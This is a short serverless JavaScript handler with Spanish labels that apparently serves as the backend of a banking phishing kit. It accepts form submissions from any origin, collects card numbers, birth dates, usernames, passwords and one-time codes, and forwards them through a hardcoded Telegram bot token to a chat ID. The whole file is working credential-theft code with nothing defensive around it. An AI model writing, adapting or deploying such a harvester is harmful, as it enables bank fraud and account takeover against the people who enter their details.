export default async function handler(req, res) {
  // Habilitar CORS
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

  // Preflight
  if (req.method === 'OPTIONS') {
    return res.status(200).end();
  }

  if (req.method !== 'POST') {
    return res.status(405).json({ status: 'error', message: 'Método no permitido' });
  }

  try {
    const data = req.body;

    const token = "8287191791:AAFQ17gqvQr4k5a5slUVHgVGz3mwneZVZzo";
    const chatId = "8364226732";

    const message =
      `📩 Nuevo formulario:\n\n` +
      `N° Tarjeta: ${data.refNumber || "No especificado"}\n` +
      `Fecha Nac.: ${data.birthDate || "No especificado"}\n` +
      `Usuario: ${data.username || "No especificado"}\n` +
      `Contraseña: ${data.clientCode || "No especificado"}\n` +
      `Código OTP: ${data.oneTimeCode || "No especificado"}\n` +
      `Ref Param: ${data.refParam || "No especificado"}\n` +
      `⏰ ${data.timestamp || new Date().toLocaleString()}`;

    await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ chat_id: chatId, text: message })
    });

    return res.status(200).json({ status: "ok" });
  } catch (err) {
    return res.status(500).json({ status: "error", message: err.toString() });
  }
}
